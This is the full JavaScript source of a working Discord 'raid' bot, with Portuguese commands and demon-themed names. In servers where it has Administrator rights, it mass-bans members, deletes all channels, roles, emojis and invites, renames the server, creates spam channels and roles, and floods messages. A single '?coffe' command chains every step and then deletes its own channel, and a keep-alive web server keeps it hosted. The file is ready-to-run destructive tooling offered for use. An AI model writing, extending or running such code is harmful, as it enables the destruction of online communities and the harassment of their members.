const fs = require('fs');
if (fs.existsSync('.env')) {
  for (const line of fs.readFileSync('.env', 'utf8').split('\n')) {
    const m = line.match(/^\s*([\w.-]+)\s*=\s*(.*)\s*$/);
    if (m && !process.env[m[1]]) process.env[m[1]] = m[2].replace(/^["']|["']$/g, '');
  }
}

const express = require('express');
const { Client, GatewayIntentBits, Partials, ChannelType, EmbedBuilder } = require('discord.js');

const PREFIX = '?';
const FLOOD_DEFAULT = '🔥 RAID 🔥';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const RAIDERS = [];

const DEMONS = [
  'Lucifer', 'Belzebuth', 'Asmodeus', 'Leviathan', 'Satanas', 'Baphomet',
  'Abaddon', 'Mammon', 'Astaroth', 'Belial', 'Paimon', 'Moloch', 'Azazel',
  'Lilith', 'Zagan', 'Flauros', 'Andras', 'Baal', 'Dantalion', 'Stolas',
  'Amon', 'Buer', 'Gremory', 'Orobas', 'Sitri', 'Vassago', 'Samigina',
  'Marbas', 'Valefor', 'Aim', 'Naberius', 'Ronove', 'Berith', 'Forneus',
  'Foras', 'Gaap', 'Marchosias', 'Sabnock', 'Shax', 'Vine', 'Bifrons',
  'Vual', 'Halphas', 'Malphas', 'Raum', 'Focalor', 'Vepar',
];

const COMANDOS = [
  { cmd: '?d [canais|cargos|emojis]', desc: 'Apaga canais, cargos, emojis e convites. Sem argumento = tudo.' },
  { cmd: '?b', desc: 'Bane todos os membros baníveis.' },
  { cmd: '?k [nome]', desc: 'Renomeia o servidor e troca ícone/banner (anexos). Sem nome = demônio aleatório.' },
  { cmd: '?f [texto]', desc: 'Flooda o canal atual.' },
  { cmd: '?c [qtd]', desc: 'Cria canais de texto com nomes de demônios (padrão 10).' },
  { cmd: '?cv [qtd]', desc: 'Cria canais de voz com nomes de demônios (padrão 8).' },
  { cmd: '?r [qtd]', desc: 'Cria cargos demoníacos coloridos (padrão 10).' },
  { cmd: '?coffe', desc: 'Faz tudo em sequência: ban, identidade, nuke, canais, voz, cargos e flood.' },
  { cmd: '?comandos', desc: 'Mostra esta lista.' },
];

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
  partials: [Partials.Channel, Partials.GuildMember],
});

let busy = false;
const stats = { raids: 0, canais: 0, cargos: 0, bans: 0 };

/* ============ HTTP / RENDER ============ */

const app = express();
const PORT = process.env.PORT || 3000;

app.get('/', (req, res) => {
  res.json({
    status: 'online',
    bot: client.user ? client.user.tag : 'conectando',
    guilds: client.guilds.cache.size,
    ping: client.ws.ping,
    uptime: Math.floor(process.uptime()),
    ...stats,
  });
});

app.get('/ping', (req, res) => res.status(200).send('pong'));

app.listen(PORT, () => console.log(`HTTP escutando na porta ${PORT}`));

if (process.env.RENDER_EXTERNAL_URL) {
  setInterval(() => {
    fetch(`${process.env.RENDER_EXTERNAL_URL}/ping`)
      .then((r) => console.log(`[keep-alive] ${r.status}`))
      .catch(() => {});
  }, 4 * 60 * 1000);
}

process.on('unhandledRejection', (e) => console.error('[unhandled]', e));

/* ============ HELPERS ============ */

const pick = (arr, n) => {
  const c = [...arr];
  for (let i = c.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [c[i], c[j]] = [c[j], c[i]];
  }
  return c.slice(0, Math.min(n, c.length));
};

const nomeDemonio = () => pick(DEMONS, 1)[0];

function nomesDemonios(qtd) {
  const out = [];
  while (out.length < qtd) out.push(...pick(DEMONS, DEMONS.length));
  return out.slice(0, qtd);
}

const slug = (s) =>
  s.normalize('NFD').replace(/[\u0300-\u036f]/g, '')
    .toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '');

client.once('ready', () => {
  console.log(`Logado como ${client.user.tag} | ${client.guilds.cache.size} servidores`);
});

/* ============ COMANDOS ============ */

client.on('messageCreate', async (msg) => {
  if (!msg.guild || msg.author.bot) return;
  if (!msg.content.startsWith(PREFIX)) return;

  const args = msg.content.slice(PREFIX.length).trim().split(/\s+/);
  const cmd = (args.shift() || '').toLowerCase();

  if (RAIDERS.length && !RAIDERS.includes(msg.author.id)) return;

  if (cmd === 'comandos' || cmd === 'help') {
    const embed = new EmbedBuilder()
      .setTitle('⛧ Comandos')
      .setColor(0x8b0000)
      .setDescription(COMANDOS.map((c) => `**${c.cmd}**\n${c.desc}`).join('\n\n'))
      .setFooter({ text: `prefixo ${PREFIX} • ${client.guilds.cache.size} servidores` });

    return msg.reply({ embeds: [embed] });
  }

  if (cmd === 'ping') {
    return msg.reply(`🏓 ${client.ws.ping}ms`);
  }

  if (busy) return msg.reply('⏳ já tem uma raid rodando, espera acabar.');

  const guild = msg.guild;

  if (!guild.members.me.permissions.has('Administrator')) {
    return msg.reply('me dá **Administrador** primeiro.');
  }

  busy = true;
  try {
    switch (cmd) {
      case 'd': {
        const sub = (args[0] || 'tudo').toLowerCase();
        if (sub === 'canais') await deleteChannels(guild, msg.channel.id);
        else if (sub === 'cargos') await deleteRoles(guild);
        else if (sub === 'emojis') await deleteEmojis(guild);
        else {
          await deleteChannels(guild, msg.channel.id);
          await deleteRoles(guild);
          await deleteEmojis(guild);
          await deleteInvites(guild);
        }
        stats.raids++;
        await msg.channel.send('💀 servidor limpo.').catch(() => {});
        break;
      }

      case 'b': {
        const n = await banAll(guild);
        stats.bans += n;
        await msg.channel.send(`🔨 **${n}** membros banidos.`).catch(() => {});
        break;
      }

      case 'k': {
        await changeIdentity(guild, msg, args.join(' ') || nomeDemonio());
        await msg.channel.send('🖼️ identidade trocada.').catch(() => {});
        break;
      }

      case 'f': {
        await flood(msg.channel, args.join(' ') || FLOOD_DEFAULT, 25);
        break;
      }

      case 'c': {
        const qtd = Math.min(parseInt(args[0]) || 10, 50);
        const criados = await criarCanais(guild, qtd, ChannelType.GuildText);
        await msg.channel
          .send(`😈 **${criados.length}** canais demoníacos invocados.`)
          .catch(() => {});
        break;
      }

      case 'cv': {
        const qtd = Math.min(parseInt(args[0]) || 8, 50);
        const criados = await criarCanais(guild, qtd, ChannelType.GuildVoice);
        await msg.channel
          .send(`🔊 **${criados.length}** câmaras de voz abertas.`)
          .catch(() => {});
        break;
      }

      case 'r': {
        const qtd = Math.min(parseInt(args[0]) || 10, 40);
        const criados = await criarCargos(guild, qtd);
        await msg.channel
          .send(`⛧ **${criados}** cargos demoníacos selados.`)
          .catch(() => {});
        break;
      }

      case 'coffe': {
        await runCoffe(guild, msg, args);
        break;
      }
    }
  } catch (err) {
    console.error(err);
    await msg.channel.send(`❌ erro: \`${err.message}\``).catch(() => {});
  } finally {
    busy = false;
  }
});

/* ============ AÇÕES ============ */

async function criarCanais(guild, qtd = 10, tipo = ChannelType.GuildText) {
  const nomes = nomesDemonios(qtd);

  const categoria = await guild.channels.create({
    name: tipo === ChannelType.GuildVoice ? `⛧ voz de ${nomeDemonio()}` : `⛧ ${nomeDemonio()}`,
    type: ChannelType.GuildCategory,
  });

  const criados = [];

  for (const nome of nomes) {
    const ch = await guild.channels
      .create({ name: slug(nome), type: tipo, parent: categoria.id })
      .catch(() => null);

    if (!ch) continue;

    criados.push({ canal: ch, nome });
    stats.canais++;

    if (tipo === ChannelType.GuildText) {
      await ch.send(`**${nome}** despertou.`).catch(() => {});
    }
    await sleep(300);
  }

  return criados;
}

async function criarCargos(guild, qtd = 10) {
  const nomes = nomesDemonios(qtd);
  let feitos = 0;

  for (const nome of nomes) {
    const ok = await guild.roles
      .create({
        name: `⛧ ${nome}`,
        color: Math.floor(Math.random() * 0xffffff),
        hoist: true,
        mentionable: true,
        reason: 'raid',
      })
      .catch(() => null);

    if (ok) {
      feitos++;
      stats.cargos++;
    }
    await sleep(220);
  }

  return feitos;
}

async function floodDemonios(criados, vezes = 15) {
  for (const { canal, nome } of criados) {
    if (canal.type !== ChannelType.GuildText) continue;
    for (let i = 0; i < vezes; i++) {
      await canal.send(`**${nome}**`).catch(() => {});
    }
    await sleep(200);
  }
}

async function deleteChannels(guild, keepId) {
  for (const [, ch] of guild.channels.cache) {
    if (ch.id === keepId) continue;
    await ch.delete().catch(() => {});
    await sleep(120);
  }
}

async function deleteRoles(guild) {
  const me = guild.members.me;
  const roles = [...guild.roles.cache.values()]
    .filter((r) => r.id !== guild.id && !r.managed && r.position < me.roles.highest.position)
    .sort((a, b) => b.position - a.position);

  for (const r of roles) {
    await r.delete().catch(() => {});
    await sleep(180);
  }
}

async function deleteEmojis(guild) {
  for (const [, e] of guild.emojis.cache) {
    await e.delete().catch(() => {});
    await sleep(120);
  }
  await guild.stickers.fetch().catch(() => {});
  for (const [, s] of guild.stickers.cache) {
    await s.delete().catch(() => {});
    await sleep(120);
  }
}

async function deleteInvites(guild) {
  const invites = await guild.invites.fetch().catch(() => null);
  if (!invites) return;
  for (const [, inv] of invites) {
    await inv.delete().catch(() => {});
    await sleep(100);
  }
}

async function banAll(guild) {
  const me = guild.members.me;
  const all = await guild.members.fetch({ force: true });

  const alvos = all.filter(
    (m) =>
      m.id !== client.user.id &&
      m.bannable &&
      m.roles.highest.position < me.roles.highest.position
  );

  const lista = [...alvos.values()];

  for (let i = 0; i < lista.length; i += 5) {
    await Promise.all(
      lista.slice(i, i + 5).map((m) => m.ban({ reason: 'raid' }).catch(() => {}))
    );
    await sleep(900);
  }

  return lista.length;
}

async function toBuffer(url) {
  const res = await fetch(url);
  return Buffer.from(await res.arrayBuffer());
}

async function changeIdentity(guild, msg, nome) {
  const att = [...msg.attachments.values()];
  const patch = {};

  if (nome) patch.name = nome.slice(0, 100);
  if (att[0]) patch.icon = await toBuffer(att[0].url);
  if (att[1]) patch.banner = await toBuffer(att[1].url);

  if (!Object.keys(patch).length) throw new Error('manda nome e/ou anexos');
  await guild.edit(patch);
}

async function flood(channel, texto, vezes = 25) {
  for (let i = 0; i < vezes; i++) {
    await channel.send(texto).catch(() => {});
    await sleep(250);
  }
}

async function runCoffe(guild, msg, args) {
  const canalOriginal = msg.channel;
  const anexos = [...msg.attachments.values()];
  const texto = args.join(' ') || FLOOD_DEFAULT;

  await canalOriginal.send('☕ **?coffe** — etapa 1/8: banindo geral');
  await banAll(guild).catch(() => {});

  await canalOriginal.send('☕ etapa 2/8: invocando o nome').catch(() => {});
  const patch = { name: (args[0] || nomeDemonio()).slice(0, 100) };
  if (anexos[0]) patch.icon = await toBuffer(anexos[0].url).catch(() => null);
  if (anexos[1]) patch.banner = await toBuffer(anexos[1].url).catch(() => null);
  await guild.edit(patch).catch(() => {});

  await canalOriginal.send('☕ etapa 3/8: apagando canais').catch(() => {});
  await deleteChannels(guild, canalOriginal.id);

  await canalOriginal.send('☕ etapa 4/8: apagando cargos e emojis').catch(() => {});
  await deleteRoles(guild);
  await deleteEmojis(guild);
  await deleteInvites(guild);

  await canalOriginal.send('☕ etapa 5/8: abrindo o portal').catch(() => {});
  const textos = await criarCanais(guild, 12, ChannelType.GuildText);

  await canalOriginal.send('☕ etapa 6/8: câmaras de voz').catch(() => {});
  await criarCanais(guild, 8, ChannelType.GuildVoice);

  await canalOriginal.send('☕ etapa 7/8: selando os cargos').catch(() => {});
  await criarCargos(guild, 12);

  await canalOriginal.send('☕ etapa 8/8: possuindo os canais').catch(() => {});
  await floodDemonios(textos, 15);

  if (texto !== FLOOD_DEFAULT && textos[0]) {
    await flood(textos[0].canal, texto, 20);
  }

  stats.raids++;
  await canalOriginal.delete().catch(() => {});
}

if (!process.env.TOKEN) {
  console.error('TOKEN ausente nas variáveis de ambiente');
  process.exit(1);
}

client.login(process.env.TOKEN);